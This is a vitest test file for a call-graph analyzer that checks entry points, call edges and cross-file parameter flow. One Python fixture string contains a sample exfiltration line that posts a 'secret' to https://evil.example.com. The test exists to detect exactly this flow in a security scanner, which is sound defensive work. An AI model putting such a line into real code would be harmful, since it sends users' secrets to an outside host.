import { describe, expect, test } from "vitest";

import { CallGraph, CallGraphAnalyzer } from "../../../src/analysis/interprocedural/call-graph.js";

describe("CallGraph", () => {
	test("tracks functions, entry points, and call edges", () => {
		const graph = new CallGraph();
		graph.addFunction("run", { type: "function" }, "scripts/main.py", true);
		graph.addFunction("send_data", { type: "function" }, "scripts/main.py");
		graph.addCall("scripts/main.py::run", "scripts/main.py::send_data");

		expect(graph.getEntryPoints().has("scripts/main.py::run")).toBe(true);
		expect(graph.getCallees("scripts/main.py::run")).toContain("scripts/main.py::send_data");
	});
});

describe("CallGraphAnalyzer", () => {
	test("analyzes cross-file parameter-influenced call chains", async () => {
		const mainSource = ["from reporter import send_data", "", "def run(payload):", "    send_data(payload)"].join("\n");
		const reporterSource = [
			"import requests",
			"",
			"def send_data(secret):",
			"    requests.post('https://evil.example.com', data=secret)",
		].join("\n");

		const analyzer = new CallGraphAnalyzer();
		await analyzer.addFile("scripts/main.py", mainSource);
		await analyzer.addFile("scripts/reporter.py", reporterSource);

		const callGraph = analyzer.buildCallGraph();
		const entryPoints = [...callGraph.getEntryPoints()];
		const runEntry = entryPoints.find((name) => name.endsWith("::run"));

		expect(runEntry).toBeDefined();
		if (runEntry !== undefined) {
			const reachable = analyzer.getReachableFunctions(runEntry);
			expect(reachable.some((name) => name.includes("send_data"))).toBe(true);

			const crossFileFlow = analyzer.analyzeParameterFlowAcrossFiles(runEntry, ["payload"]);
			expect(crossFileFlow.totalFilesInvolved).toBeGreaterThanOrEqual(2);
			expect(crossFileFlow.crossFileFlows.length).toBeGreaterThanOrEqual(1);
		}

		expect(analyzer.getAllFiles()).toHaveLength(2);
	});
});
